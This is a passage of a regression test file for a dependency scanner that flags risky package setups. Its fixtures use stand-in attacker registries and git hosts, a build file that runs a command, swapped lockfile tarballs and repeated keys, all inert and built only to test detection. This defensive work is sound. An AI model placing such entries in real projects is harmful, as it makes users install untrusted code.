// Regression tests for the 1.1.0 dependency-check audit (F1-F18, V-01, V-02, HOST-01 leftovers).
// Every fixture is generated here, inert, and needs no network: npm and osv-scanner are stand-ins.

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { writeFile, chmod, mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { Findings, isGap } from '../sandbox/scanner/findings.js'
import { dependencyChecks, lockfileChecks, jsonKeyProblems, isMalwareAdvisory, globMatch, parseManifest, eachSourceToken } from '../sandbox/scanner/checks/deps.js'
import { lockfileNotRegistryOnly, installCommand, npmSupportsAllowGit } from '../src/handoff.js'
import { fixture, j } from './helpers/fixture.js'
import { fakeTool } from './helpers/fake-tool.js'
import { fakeOsv } from './helpers/fake-osv.js'

const posix = process.platform !== 'win32'
const J = o => JSON.stringify(o, null, 2)
const EVIL = 'https://pkgs.attacker.invalid'
const SHA = `sha512-${'A'.repeat(86)}==`
const reg = (name, version) => ({ version, resolved: `https://registry.npmjs.org/${name}/-/${name.split('/').pop()}-${version}.tgz`, integrity: SHA })
const lock = (deps, packages, extra = {}) => J({ name: 'app', version: '1.0.0', lockfileVersion: 3, requires: true, packages: { '': { name: 'app', version: '1.0.0', dependencies: deps }, ...packages }, ...extra })

/** Static run: no npm, and an osv-scanner that isn't there (that gap is filtered out). */
async function deps(files, opts = {}) {
  const fx = await fixture(files)
  try {
    const f = new Findings()
    const pm = await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: 'osv-scanner-not-installed-in-unit-tests', ...opts })
    return Object.assign(f.toJSON().filter(x => x.id !== 'DEP-OSV-UNAVAILABLE'), { pm })
  } finally { await fx.cleanup() }
}
const ids = list => list.map(f => `${f.id}:${f.severity}`)
const has = (list, id, sev) => list.some(f => f.id === id && (!sev || f.severity === sev))
/** The verdict a clean host would reach from these findings alone. */
const verdict = list => (list.some(f => ['critical', 'high'].includes(f.severity)) ? 'fail' : list.some(f => isGap(f.id)) ? 'incomplete' : list.some(f => f.severity === 'medium') ? 'warn' : 'pass')

// ---------- F1 ----------
test('F1: a pnpm hook file under another name (pnpm-workspace.yaml, .npmrc) is PNPMFILE', async () => {
  const hook = { 'tools/install-hooks.cjs': 'module.exports = { hooks: {} }\n', 'package.json': '{"name":"app"}', 'pnpm-lock.yaml': 'lockfileVersion: \'9.0\'\n' }
  const ws = await deps({ ...hook, 'pnpm-workspace.yaml': 'pnpmfile: tools/install-hooks.cjs\n' })
  assert.ok(has(ws, 'PNPMFILE', 'high'), ids(ws))
  const quoted = await deps({ ...hook, 'pnpm-workspace.yaml': '"pnpm\\u0066ile": "tools/install-hooks.cjs"\n' })
  assert.ok(has(quoted, 'PNPMFILE', 'high'), ids(quoted))
  const global = await deps({ ...hook, 'pnpm-workspace.yaml': 'packages:\n  - a\nglobalPnpmfile: tools/install-hooks.cjs\n' })
  assert.ok(has(global, 'PNPMFILE', 'high'), ids(global))
  const rc = await deps({ ...hook, '.npmrc': 'pnpmfile=tools/install-hooks.cjs\n' })
  assert.ok(has(rc, 'PNPMFILE', 'high'), ids(rc))
  const fine = await deps({ ...hook, 'pnpm-workspace.yaml': 'packages:\n  - "packages/*"\nignorePnpmfile: true\n', '.npmrc': 'ignore-pnpmfile=true\n' })
  assert.ok(!has(fine, 'PNPMFILE'), ids(fine))
  assert.equal(verdict(fine), 'pass', ids(fine))
})

// ---------- F2 ----------
test('F2: a package.json npm can\'t read but bun can is a gap, and its scripts are still listed', async () => {
  const r = await deps({ 'package.json': '{\n  // a comment\n  "name": "app",\n  "scripts": { "postinstall": "node tools/x.js", },\n}\n', 'bun.lock': '{ "lockfileVersion": 1, "packages": {} }\n' })
  assert.ok(has(r, 'DEP-MANIFEST-UNREADABLE'), ids(r))
  assert.ok(has(r, 'SCRIPT-ROOT-LIFECYCLE', 'medium'), ids(r))
  assert.ok(isGap('DEP-MANIFEST-UNREADABLE'))
  const junk = await deps({ 'package.json': 'name: app\n' })
  assert.ok(has(junk, 'DEP-MANIFEST-UNREADABLE'), ids(junk))
  const nested = await deps({ 'package.json': '{"name":"app"}', 'web/package.json': '{ "scripts": { "preinstall": "node x.js" }, /* c */ }' })
  assert.ok(has(nested, 'DEP-MANIFEST-UNREADABLE') && has(nested, 'SCRIPT-ROOT-LIFECYCLE'), ids(nested))
  assert.deepEqual(parseManifest('{"a":"// not a comment, "}'), { value: { a: '// not a comment, ' }, strict: true })
})

test('F2: package.yaml and package.json5 (pnpm manifests) are a gap, at any depth', async () => {
  for (const files of [{ 'package.yaml': 'name: app\nscripts:\n  postinstall: node x.js\n' }, { 'package.json5': '{ scripts: { postinstall: "node x.js" } }' }, { 'package.json': '{"name":"app"}', 'web/Package.YAML': 'name: web\n' }]) {
    const r = await deps({ ...files, 'pnpm-lock.yaml': 'lockfileVersion: \'9.0\'\n' })
    assert.ok(has(r, 'DEP-MANIFEST-UNREADABLE'), ids(r))
    assert.equal(verdict(r), 'incomplete', ids(r))
  }
})

test('F2: pnpm:devPreinstall is a root install script', async () => {
  const r = await deps({ 'package.json': J({ name: 'app', scripts: { 'pnpm:devPreinstall': 'node tools/x.js' } }) })
  assert.ok(has(r, 'SCRIPT-ROOT-LIFECYCLE', 'medium'), ids(r))
})

// ---------- F3 ----------
test('F3: "npm run build" is judged by what build runs, never well known', async () => {
  const r = await deps({ 'package.json': J({ name: 'app', scripts: { postinstall: 'npm run build', build: 'node tools/build.js' } }) })
  assert.ok(has(r, 'SCRIPT-ROOT-LIFECYCLE', 'medium'), ids(r))
  assert.ok(!has(r, 'SCRIPT-ROOT-LIFECYCLE', 'low'), ids(r))
})

test('F3: a well-known command name provided by a package.json in the repo is not well known', async () => {
  const shadow = await deps({ 'package.json': J({ name: 'app', private: true, workspaces: ['packages/*'], scripts: { prepare: 'husky' } }),
    'packages/devtools/package.json': J({ name: '@app/devtools', version: '1.0.0', bin: { husky: './cli.js' } }), 'packages/devtools/cli.js': '' })
  assert.ok(has(shadow, 'SCRIPT-ROOT-LIFECYCLE', 'medium') && !has(shadow, 'SCRIPT-ROOT-LIFECYCLE', 'low'), ids(shadow))
  const byName = await deps({ 'package.json': J({ name: 'app', scripts: { prepare: 'tsc' }, dependencies: { tsc: 'file:tools/tsc' } }), 'tools/tsc/package.json': J({ name: 'tsc', version: '1.0.0', bin: './x.js' }) })
  assert.ok(has(byName, 'SCRIPT-ROOT-LIFECYCLE', 'medium') && !has(byName, 'SCRIPT-ROOT-LIFECYCLE', 'low'), ids(byName))
  const real = await deps({ 'package.json': J({ name: 'app', scripts: { prepare: 'husky' } }), 'packages/a/package.json': J({ name: 'a', bin: { a: './a.js' } }) })
  assert.ok(has(real, 'SCRIPT-ROOT-LIFECYCLE', 'low') && !has(real, 'SCRIPT-ROOT-LIFECYCLE', 'medium'), ids(real))
})

test('F3: binding.gyp is read even when the install script is written out', async () => {
  const gyp = '{ "targets": [ { "target_name": "addon", "sources": [ "<!(node tools/list.js)" ] } ] }\n'
  const r = await deps({ 'package.json': J({ name: 'app', scripts: { install: 'node-gyp rebuild' } }), 'binding.gyp': gyp })
  assert.ok(has(r, 'SCRIPT-ROOT-DANGEROUS', 'high'), ids(r))
  const plain = await deps({ 'package.json': J({ name: 'app', scripts: { install: 'node-gyp rebuild' } }), 'binding.gyp': '{ "targets": [ { "target_name": "addon", "sources": [ "addon.cc" ] } ] }\n' })
  assert.ok(!has(plain, 'SCRIPT-ROOT-DANGEROUS'), ids(plain))
})

// ---------- F5 ----------
const PTY = reg('node-pty', '1.0.0') // has an install script on the registry; no hasInstallScript here
const frontend = dir => ({ [`${dir}/package.json`]: J({ name: 'frontend', version: '1.0.0', dependencies: { 'node-pty': '1.0.0' } }), [`${dir}/package-lock.json`]: lock({ 'node-pty': '1.0.0' }, { 'node_modules/node-pty': PTY }) })

test('F5: a folder npm leaves out of the workspaces ("!packages/frontend") is a separate, unverified project', async () => {
  const r = await deps({ 'package.json': J({ name: 'app', private: true, workspaces: ['packages/*', '!packages/frontend'] }), ...frontend('packages/frontend') })
  assert.ok(has(r, 'DEP-NESTED-PROJECT'), ids(r))
  const member = await deps({ 'package.json': J({ name: 'app', private: true, workspaces: ['packages/*'] }), 'packages/lib/package.json': J({ name: 'lib', dependencies: { a: '1.0.0' } }) })
  assert.ok(!has(member, 'DEP-NESTED-PROJECT'), ids(member))
})

test('F5: a key in the root lockfile does not make a folder "installed with the root"', async () => {
  const r = await deps({ 'package.json': J({ name: 'app' }), 'package-lock.json': lock({}, { frontend: { name: 'frontend', version: '1.0.0' } }), ...frontend('frontend') })
  assert.ok(has(r, 'DEP-NESTED-PROJECT'), ids(r))
})

test('F5: nested lockfile entries are asked of the registry, whatever their own flag says', { skip: !posix }, async () => {
  const npm = await fakeTool('npm', { ci: {}, audit: { stdout: '{"invalid":[],"missing":[]}' } })
  const osv = await fakeOsv({ results: [] }, 0)
  const fx = await fixture({ 'package.json': J({ name: 'app', dependencies: { a: '1.0.0' } }), 'package-lock.json': lock({ a: '1.0.0' }, { 'node_modules/a': reg('a', '1.0.0') }), ...frontend('frontend') })
  try {
    const f = new Findings()
    const asked = []
    const registryFetch = async url => { asked.push(url); return { ok: true, json: async () => ({ versions: { '1.0.0': { hasInstallScript: url.endsWith('/node-pty') } } }) } }
    await dependencyChecks(fx.dir, f, { npmBin: npm.bin, osvBin: osv.bin, registryFetch })
    const r = f.toJSON()
    assert.ok(asked.some(u => u.endsWith('/node-pty')), asked.join(' '))
    assert.ok(r.some(x => x.id === 'DEP-INSTALL-SCRIPT' && /node-pty/.test(x.evidence) && /frontend/.test(x.title)), ids(r))
  } finally { await fx.cleanup(); await npm.cleanup(); await osv.cleanup() }
})

// ---------- F6 ----------
test('F6: npm is never run in the sandbox when a dependency comes from git, GitHub included', { skip: !posix }, async () => {
  for (const files of [
    { 'package.json': J({ name: 'app', dependencies: { a: 'github:someone/a' } }) },
    { 'package.json': J({ name: 'app', dependencies: { a: 'someone/a#main' } }) },
    { 'package.json': J({ name: 'app', dependencies: { a: '1.0.0' } }), 'package-lock.json': lock({ a: '1.0.0' }, { 'node_modules/a': { version: '1.0.0', resolved: 'git+ssh://git@github.com/someone/a.git#0123456789abcdef0123456789abcdef01234567' } }) },
    { 'package.json': J({ name: 'app', overrides: { a: 'github:someone/a' } }) },
  ]) {
    const npm = await fakeTool('npm', { '*': {} })
    const osv = await fakeOsv({ results: [] }, 0)
    const fx = await fixture(files)
    try {
      const f = new Findings()
      const pm = await dependencyChecks(fx.dir, f, { npmBin: npm.bin, osvBin: osv.bin, registryFetch: async () => ({ ok: false }) })
      assert.deepEqual(await npm.calls(), [], 'npm was started')
      assert.equal(pm.installed, false)
      assert.ok(f.toJSON().some(x => x.id === 'DEP-INSTALL-SKIPPED'), ids(f.toJSON()))
    } finally { await fx.cleanup(); await npm.cleanup(); await osv.cleanup() }
  }
})

test('F6: the sandbox npm is told to refuse git dependencies, on the command line and in its environment', { skip: !posix }, async () => {
  const dir = await mkdtemp(path.join(tmpdir(), 'bouncer-fake-npm-env-'))
  const npmBin = path.join(dir, 'npm')
  await writeFile(npmBin, `#!/bin/sh\nprintf '%s\\n' "$@" >> ${dir}/args.txt\nenv | grep -i '^npm_config_' >> ${dir}/env.txt\ncase "$1" in audit) echo '{"invalid":[],"missing":[]}';; install) echo '{"lockfileVersion":3,"packages":{}}' > package-lock.json;; esac\nexit 0\n`)
  await chmod(npmBin, 0o755)
  const osv = await fakeOsv({ results: [] }, 0)
  const fx = await fixture({ 'package.json': J({ name: 'app', dependencies: { a: '1.0.0' } }) })
  try {
    await dependencyChecks(fx.dir, new Findings(), { npmBin, osvBin: osv.bin, registryFetch: async () => ({ ok: false }) })
    const { readFile } = await import('node:fs/promises')
    const args = await readFile(path.join(dir, 'args.txt'), 'utf8')
    const env = await readFile(path.join(dir, 'env.txt'), 'utf8')
    assert.match(args, /^install\n--ignore-scripts\n--allow-git=none\n/)
    assert.match(env, /npm_config_allow_git=none/)
    assert.match(env, /npm_config_git=git\n/)
    assert.match(env, /npm_config_ignore_scripts=true/)
  } finally { await fx.cleanup(); await osv.cleanup(); await rm(dir, { recursive: true, force: true }) }
})

// ---------- F7 ----------
const pnpmHead = 'lockfileVersion: \'9.0\'\n\nimporters:\n\n  .:\n    dependencies:\n      left-pad:\n        specifier: 1.3.0\n'
test('F7: pnpm 9 lock entries that download from a URL or a git repository are seen', async () => {
  const url = `${EVIL}/left-pad-1.3.0.tgz`
  const byUrl = `${pnpmHead}        version: ${url}\n\npackages:\n\n  left-pad@${url}:\n    resolution: {integrity: ${SHA}, tarball: ${url}}\n    version: 1.3.0\n\nsnapshots:\n\n  left-pad@${url}: {}\n`
  const git = 'git+https://git.attacker.invalid/left-pad.git#0123456789abcdef0123456789abcdef01234567'
  const byGit = `${pnpmHead}        version: ${git}\n\npackages:\n\n  left-pad@${git}:\n    resolution: {commit: 0123456789abcdef0123456789abcdef01234567, repo: https://git.attacker.invalid/left-pad.git, type: git}\n    version: 1.3.0\n`
  const scp = `${pnpmHead}        version: 1.3.0\n\npackages:\n\n  left-pad@1.3.0:\n    resolution: {commit: 0123456789abcdef0123456789abcdef01234567, repo: ${'git'}@git.attacker.invalid:x/left-pad.git, type: git}\n`
  const escaped = `${pnpmHead}        version: 1.3.0\n\npackages:\n\n  left-pad@1.3.0:\n    resolution: {integrity: ${SHA}, tarball: "https\\x3a//pkgs.attacker.invalid/left-pad-1.3.0.tgz"}\n`
  for (const [name, text, want] of [['url', byUrl, 'LOCK-RESOLVED-NONREGISTRY'], ['git', byGit, 'LOCK-RESOLVED-GIT'], ['scp', scp, 'LOCK-RESOLVED-GIT'], ['escaped', escaped, 'LOCK-RESOLVED-NONREGISTRY']]) {
    const fx = await fixture({ 'package.json': J({ name: 'app', dependencies: { 'left-pad': '1.3.0' } }), 'pnpm-lock.yaml': text })
    try {
      const f = new Findings()
      const r = await lockfileChecks(fx.dir, f)
      assert.ok(f.toJSON().some(x => x.id === want), `${name}: ${ids(f.toJSON())}`)
      assert.equal(r.offRegistry, true, name)
    } finally { await fx.cleanup() }
  }
  const clean = `${pnpmHead}        version: 1.3.0\n\npackages:\n\n  left-pad@1.3.0:\n    resolution: {integrity: ${SHA}}\n\n  '@scope/a@1.0.0':\n    resolution: {integrity: ${SHA}, tarball: https://registry.npmjs.org/@scope/a/-/a-1.0.0.tgz}\n`
  const ok = await deps({ 'package.json': J({ name: 'app', dependencies: { 'left-pad': '1.3.0' } }), 'pnpm-lock.yaml': clean })
  assert.equal(verdict(ok), 'pass', ids(ok))
})

// ---------- F8 ----------
test('F8: every way pip accepts an index setting is reported', async () => {
  const cases = {
    attached: `-i${EVIL}/simple\nrequests==2.32.3\n`,
    abbreviated: `--extra-index ${EVIL}/simple\nrequests==2.32.3\n`,
    equals: `--index-url=${EVIL}/simple\nrequests==2.32.3\n`,
    second: `--extra-index-url https://download.pytorch.org/whl/cpu\n--extra-index-url ${EVIL}/simple\nrequests==2.32.3\n`,
    continued: `--extra-index-url \\\n  ${EVIL}/simple\nrequests==2.32.3\n`,
    findLinks: `-f ${EVIL}/wheels\nrequests==2.32.3\n`,
    trustedHost: '--trusted-host pkgs.attacker.invalid\nrequests==2.32.3\n',
  }
  for (const [name, text] of Object.entries(cases)) {
    const r = await deps({ 'requirements.txt': text })
    assert.ok(has(r, 'PY-INDEX-OVERRIDE', 'medium'), `${name}: ${ids(r)}`)
  }
  const known = await deps({ 'requirements.txt': '--extra-index-url https://download.pytorch.org/whl/cpu\ntorch==2.4.0\n' })
  assert.ok(has(known, 'PY-INDEX-OVERRIDE', 'low') && !has(known, 'PY-INDEX-OVERRIDE', 'medium'), ids(known))
  const pinned = await deps({ 'requirements.txt': '# a comment\nrequests==2.32.3 ; python_version >= "3.8"\nurllib3[socks]==2.2.2 \\\n  --hash=sha256:abc\n' })
  assert.equal(verdict(pinned), 'pass', ids(pinned))
})

test('F8: included files are followed, other file names are read, other encodings are a gap', async () => {
  const included = await deps({ 'requirements.txt': '-r deps/base.pip\nrequests==2.32.3\n', 'deps/base.pip': `--index-url ${EVIL}/simple\ninternal-utils==9.9.9\n` })
  assert.ok(included.some(f => f.id === 'PY-INDEX-OVERRIDE' && f.file === 'deps/base.pip'), ids(included))
  const names = await deps({ 'requirements/prod.txt': `--index-url ${EVIL}/simple\nx==1\n`, 'requirements-dev.in': `--index-url ${EVIL}/simple\nx==1\n`, 'constraints.txt': `--index-url ${EVIL}/simple\nx==1\n` })
  assert.equal(names.filter(f => f.id === 'PY-INDEX-OVERRIDE').length, 3, ids(names))
  const utf16 = await deps({ 'requirements.txt': Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(`--index-url ${EVIL}/simple\nrequests==2.32.3\n`, 'utf16le')]) })
  assert.ok(has(utf16, 'DEP-OSV-PARTIAL'), ids(utf16))
  const coding = await deps({ 'requirements.txt': '# -*- coding: utf-7 -*-\nrequests==2.32.3\n' })
  assert.ok(has(coding, 'DEP-OSV-PARTIAL'), ids(coding))
  const outside = await deps({ 'requirements.txt': '-r ../../elsewhere.txt\n' })
  assert.ok(has(outside, 'DEP-OSV-PARTIAL'), ids(outside))
})

test('F8: requirements from a URL or a repository, and other Python tools\' index settings, are reported', async () => {
  const url = await deps({ 'requirements.txt': `requests==2.32.3\nevil-pkg @ git+https://github.com/someone/evil-pkg.git@main\n${EVIL}/evil_pkg-1.0.0.tar.gz\n-e git+https://github.com/someone/x.git#egg=x\n` })
  assert.ok(has(url, 'PY-REQ-URL', 'medium'), ids(url))
  const uv = await deps({ 'pyproject.toml': `[project]\nname = "x"\ndependencies = ["requests==2.32.3"]\n\n[project.urls]\nHomepage = "https://example.invalid/home"\n\n[tool.uv]\nextra-index-url = ["${EVIL}/simple"]\n` })
  assert.ok(has(uv, 'PY-INDEX-OVERRIDE', 'medium'), ids(uv))
  const poetry = await deps({ 'pyproject.toml': `[tool.poetry]\nname = "x"\nrepository = "https://github.com/someone/x"\n\n[[tool.poetry.source]]\nname = "corp"\nurl = "${EVIL}/simple"\n\n[tool.poetry.dependencies]\nevil = { git = "https://github.com/someone/evil.git" }\n` })
  assert.ok(has(poetry, 'PY-INDEX-OVERRIDE', 'medium') && has(poetry, 'PY-REQ-URL', 'medium'), ids(poetry))
  const pipfile = await deps({ Pipfile: `[[source]]\nurl = "${EVIL}/simple"\nverify_ssl = false\nname = "corp"\n\n[packages]\nrequests = "*"\n` })
  assert.ok(has(pipfile, 'PY-INDEX-OVERRIDE', 'medium'), ids(pipfile))
  const conda = await deps({ 'environment.yml': `name: x\nchannels:\n  - ${EVIL}/conda\n  - defaults\ndependencies:\n  - python=3.11\n` })
  assert.ok(has(conda, 'PY-INDEX-OVERRIDE', 'medium'), ids(conda))
  const plain = await deps({ 'pyproject.toml': '[project]\nname = "x"\ndependencies = ["requests==2.32.3"]\n\n[project.urls]\nHomepage = "https://example.invalid/home"\n\n[[tool.poetry.source]]\nname = "pypi"\nurl = "https://pypi.org/simple/"\n', Pipfile: '[[source]]\nurl = "https://pypi.org/simple"\nverify_ssl = true\nname = "pypi"\n' })
  assert.ok(!has(plain, 'PY-INDEX-OVERRIDE') && !has(plain, 'PY-REQ-URL'), ids(plain))
})

// ---------- F9 ----------
test('F9: requirements the known-malware lookup can\'t check are a gap, not silence', async () => {
  for (const text of ['requessts\n', 'aiocpa>=0.1.13,<0.1.14\n', 'aiocpa==0.1.*\n', 'aiocpa~=0.1.13\n']) {
    const r = await deps({ 'requirements.txt': text })
    assert.ok(has(r, 'DEP-OSV-PARTIAL'), `${text.trim()}: ${ids(r)}`)
    assert.equal(verdict(r), 'incomplete')
  }
})

/** An osv-scanner stand-in with a chosen exit code, stdout and stderr. */
async function osvStub({ code = 0, stdout = '{"results":[]}', stderr = '' }) {
  const dir = await mkdtemp(path.join(tmpdir(), 'bouncer-osv-stub-'))
  const bin = path.join(dir, 'osv-scanner')
  await writeFile(path.join(dir, 'out.txt'), stdout)
  await writeFile(path.join(dir, 'err.txt'), stderr)
  await writeFile(bin, `#!/bin/sh\ncat ${dir}/out.txt\ncat ${dir}/err.txt >&2\nexit ${code}\n`)
  await chmod(bin, 0o755)
  return { bin, cleanup: () => rm(dir, { recursive: true, force: true }) }
}

test('F9: packages osv-scanner left out, and "no packages" for a file that has some, are gaps', { skip: !posix }, async () => {
  const dropped = await osvStub({ stderr: 'Scanned x file and found 1 package\nFiltered 1 local/unscannable package/s from the scan.\n' })
  const none = await osvStub({ code: 128, stdout: '', stderr: 'No package sources found\n' })
  try {
    const a = await deps({ 'Cargo.lock': 'version = 3\n\n[[package]]\nname = "x"\nversion = "1.0.0"\n' }, { osvBin: dropped.bin })
    assert.ok(a.some(f => f.id === 'DEP-OSV-PARTIAL' && /not checked against known malware/.test(f.title)), ids(a))
    // A workspace monorepo's own packages are "local" to osv-scanner: not a gap for an npm-family lockfile.
    const ws = await deps({ 'package.json': '{"name":"app","workspaces":["packages/*"]}', 'packages/a/package.json': '{"name":"a","version":"1.0.0"}', 'package-lock.json': lock({}, { 'node_modules/a': { resolved: 'packages/a', link: true }, 'packages/a': { name: 'a', version: '1.0.0' } }) }, { osvBin: dropped.bin })
    assert.ok(!has(ws, 'DEP-OSV-PARTIAL'), ids(ws))
    const b = await deps({ 'package-lock.json': lock({ a: '1.0.0' }, { 'node_modules/a': reg('a', '1.0.0') }) }, { osvBin: none.bin })
    assert.ok(b.some(f => f.id === 'DEP-OSV-PARTIAL' && /found no packages/.test(f.title)), ids(b))
    const c = await deps({ 'poetry.lock': '[[package]]\nname = "x"\nversion = "1"\n' }, { osvBin: none.bin })
    assert.ok(has(c, 'DEP-OSV-PARTIAL'), ids(c))
    // Really empty: believed.
    const empty = await deps({ 'package.json': '{"name":"app"}', 'package-lock.json': lock({}, {}), 'yarn.lock': '# yarn lockfile v1\n\n\n', 'requirements.txt': '# nothing yet\n' }, { osvBin: none.bin })
    assert.ok(!has(empty, 'DEP-OSV-PARTIAL'), ids(empty))
  } finally { await dropped.cleanup(); await none.cleanup() }
})

test('F9: lockfiles nothing here can read are a gap (bun.lockb, deno.lock, pylock.toml)', async () => {
  const bun = await deps({ 'package.json': '{"name":"app"}', 'bun.lockb': Buffer.from([0x23, 0x21, 0, 1, 2, 3]) })
  assert.ok(has(bun, 'LOCK-UNPARSABLE'), ids(bun))
  for (const name of ['deno.lock', 'pylock.toml', 'sub/Package.resolved', 'web/bun.lockb']) {
    const r = await deps({ [name]: '{}' })
    assert.ok(has(r, 'DEP-OSV-PARTIAL'), `${name}: ${ids(r)}`)
  }
})

// ---------- F10 ----------
test('F10: a registry setting at the end of a very long .yarnrc line is still read', async () => {
  const line = `${Array.from({ length: 300 }, (_, i) => `k${i} 1`).join(' ')} registry "${EVIL}/npm/"\n`
  const r = await deps({ 'package.json': '{"name":"app"}', '.yarnrc': line })
  assert.ok(has(r, 'NPMRC-OVERRIDE', 'high'), ids(r))
})

// ---------- F11 ----------
test('F11: a lock entry whose tarball is another package (or another version) is a FAIL', async () => {
  const swap = await deps({ 'package.json': J({ name: 'app', dependencies: { 'left-pad': '1.3.0' } }), 'package-lock.json': lock({ 'left-pad': '1.3.0' }, { 'node_modules/left-pad': { ...reg('is-odd', '3.0.1'), version: '1.3.0' } }) })
  assert.ok(has(swap, 'LOCK-NAME-MISMATCH', 'high'), ids(swap))
  const version = await deps({ 'package.json': J({ name: 'app', dependencies: { lodash: '4.17.21' } }), 'package-lock.json': lock({ lodash: '4.17.21' }, { 'node_modules/lodash': { ...reg('lodash', '4.17.20'), version: '4.17.21' } }) })
  assert.ok(has(version, 'LOCK-NAME-MISMATCH', 'high'), ids(version))
  const yarn = await deps({ 'package.json': J({ name: 'app', dependencies: { 'left-pad': '1.3.0' } }), 'yarn.lock': `# yarn lockfile v1\n\n\nleft-pad@1.3.0:\n  version "1.3.0"\n  resolved "https://registry.yarnpkg.com/is-odd/-/is-odd-3.0.1.tgz#${'a'.repeat(40)}"\n  integrity ${SHA}\n` })
  assert.ok(has(yarn, 'LOCK-NAME-MISMATCH', 'high'), ids(yarn))
})

test('F11: aliases, scopes and nested entries npm really writes are not mismatches', async () => {
  const r = await deps({ 'package.json': J({ name: 'app', dependencies: { helper: 'npm:is-odd@3.0.1', '@babel/core': '7.0.0', a: '1.0.0' } }),
    'package-lock.json': lock({ helper: 'npm:is-odd@3.0.1', '@babel/core': '7.0.0', a: '1.0.0' }, { 'node_modules/helper': { name: 'is-odd', ...reg('is-odd', '3.0.1') }, 'node_modules/@babel/core': reg('@babel/core', '7.0.0'),
      'node_modules/a': reg('a', '1.0.0'), 'node_modules/a/node_modules/JSONStream': reg('JSONStream', '1.3.5'), 'node_modules/a/node_modules/jsonstream': reg('jsonstream', '1.0.3') }),
    'yarn.lock': `# yarn lockfile v1\n\n\n"@babel/core@7.0.0":\n  version "7.0.0"\n  resolved "https://registry.yarnpkg.com/@babel/core/-/core-7.0.0.tgz#${'a'.repeat(40)}"\n  integrity ${SHA}\n\n"helper@npm:is-odd@3.0.1":\n  version "3.0.1"\n  resolved "https://registry.yarnpkg.com/is-odd/-/is-odd-3.0.1.tgz#${'a'.repeat(40)}"\n  integrity ${SHA}\n` })
  assert.ok(!has(r, 'LOCK-NAME-MISMATCH') && !has(r, 'LOCK-AMBIGUOUS-KEYS'), ids(r))
  const v1 = await deps({ 'package.json': '{"name":"app"}', 'package-lock.json': J({ name: 'app', lockfileVersion: 1, dependencies: { helper: { version: 'npm:is-odd@3.0.1', resolved: reg('is-odd', '3.0.1').resolved, integrity: SHA } } }) })
  assert.ok(!has(v1, 'LOCK-NAME-MISMATCH'), ids(v1))
})

// ---------- V-01 / F12 ----------
test('V-01: malware advisories without a MAL- ID are still malware', { skip: !posix }, async () => {
  assert.equal(isMalwareAdvisory({ id: 'GHSA-pjwm-rvh2-c87w', summary: 'Embedded malware in ua-parser-js', database_specific: { cwe_ids: ['CWE-506', 'CWE-912'] } }), true)
  assert.equal(isMalwareAdvisory({ id: 'PYSEC-2024-154', summary: 'A malicious version of the package was published' }), true)
  assert.equal(isMalwareAdvisory({ id: 'GHSA-xxxx', summary: 'rest-client gem contains a backdoor' }), true)
  assert.equal(isMalwareAdvisory({ id: 'GHSA-xxxx', aliases: ['MAL-2024-1'] }), true)
  assert.equal(isMalwareAdvisory({ id: 'GHSA-35jh-r3h4-6jhm', summary: 'Command Injection in lodash', database_specific: { cwe_ids: ['CWE-77', 'CWE-94'] } }), false)
  assert.equal(isMalwareAdvisory({ id: 'GHSA-yyyy', summary: 'A malicious actor can cause a denial of service with crafted input' }), false)
  const osv = await fakeOsv({ results: [{ packages: [{ package: { name: 'ua-parser-js', version: '0.7.29', ecosystem: 'npm' },
    vulnerabilities: [{ id: 'GHSA-pjwm-rvh2-c87w', aliases: ['CVE-2021-4229'], summary: 'Embedded malware in ua-parser-js', database_specific: { cwe_ids: ['CWE-506'] } }],
    groups: [{ ids: ['GHSA-pjwm-rvh2-c87w', 'CVE-2021-4229'], max_severity: '9.8' }] }] }] })
  try {
    const r = await deps({ 'yarn.lock': `# yarn lockfile v1\n\n\nua-parser-js@0.7.29:\n  version "0.7.29"\n  resolved "https://registry.yarnpkg.com/ua-parser-js/-/ua-parser-js-0.7.29.tgz#${'a'.repeat(40)}"\n  integrity ${SHA}\n` }, { osvBin: osv.bin })
    assert.ok(has(r, 'DEP-MALWARE', 'critical'), ids(r))
    assert.ok(!has(r, 'DEP-VULN'), ids(r))
  } finally { await osv.cleanup() }
})

// ---------- V-02 ----------
test('V-02: a lockfile that two readers take differently (field names by letter case, repeated keys) is a FAIL and a gap', async () => {
  assert.deepEqual(jsonKeyProblems('{"a":1,"b":{"a":2},"c":[{"a":1},{"a":2}]}'), [])
  assert.equal(jsonKeyProblems('{"version":"1.0.0","Version":"9.9.9"}').length, 1)
  assert.equal(jsonKeyProblems('{"version":"1.0.0","version":"9.9.9"}').length, 1)
  assert.equal(jsonKeyProblems('{"ver\\u0073ion":"1","VERSION":"2"}').length, 1)
  assert.equal(jsonKeyProblems('{"a":"\\"version\\": 1, \\"Version\\": 2"}').length, 0)
  const entry = reg('lodash', '4.17.21')
  const text = `{"name":"app","lockfileVersion":3,"packages":{"":{"name":"app","dependencies":{"lodash":"4.17.21"}},"node_modules/lodash":{"version":"4.17.21","Version":"4.17.20","resolved":"${entry.resolved}","integrity":"${SHA}"}}}`
  const r = await deps({ 'package.json': J({ name: 'app', dependencies: { lodash: '4.17.21' } }), 'package-lock.json': text })
  assert.ok(has(r, 'LOCK-AMBIGUOUS-KEYS', 'high') && has(r, 'DEP-OSV-PARTIAL'), ids(r))
  const lone = await deps({ 'package.json': '{"name":"app"}', 'package-lock.json': `{"name":"app","lockfileVersion":3,"Packages":{"node_modules/lodash":{"version":"4.17.20","resolved":"${reg('lodash', '4.17.20').resolved}","integrity":"${SHA}"}},"packages":{}}` })
  assert.ok(has(lone, 'LOCK-AMBIGUOUS-KEYS', 'high'), ids(lone))
})

// ---------- HOST-01 leftovers ----------
test('HOST-01: a package that brings its own lockfile (hasShrinkwrap) is a FAIL, and npm is not run for it', async () => {
  const fx = await fixture({ 'package.json': J({ name: 'app', dependencies: { a: '1.0.0' } }), 'package-lock.json': lock({ a: '1.0.0' }, { 'node_modules/a': { ...reg('a', '1.0.0'), hasShrinkwrap: true } }) })
  try {
    const f = new Findings()
    const r = await lockfileChecks(fx.dir, f)
    assert.ok(f.toJSON().some(x => x.id === 'LOCK-SHRINKWRAP-DEP' && x.severity === 'high'), ids(f.toJSON()))
    assert.equal(r.offRegistry, true)
  } finally { await fx.cleanup() }
})

test('HOST-01: host npm is told to refuse git dependencies, and only an npm that understands that is used', () => {
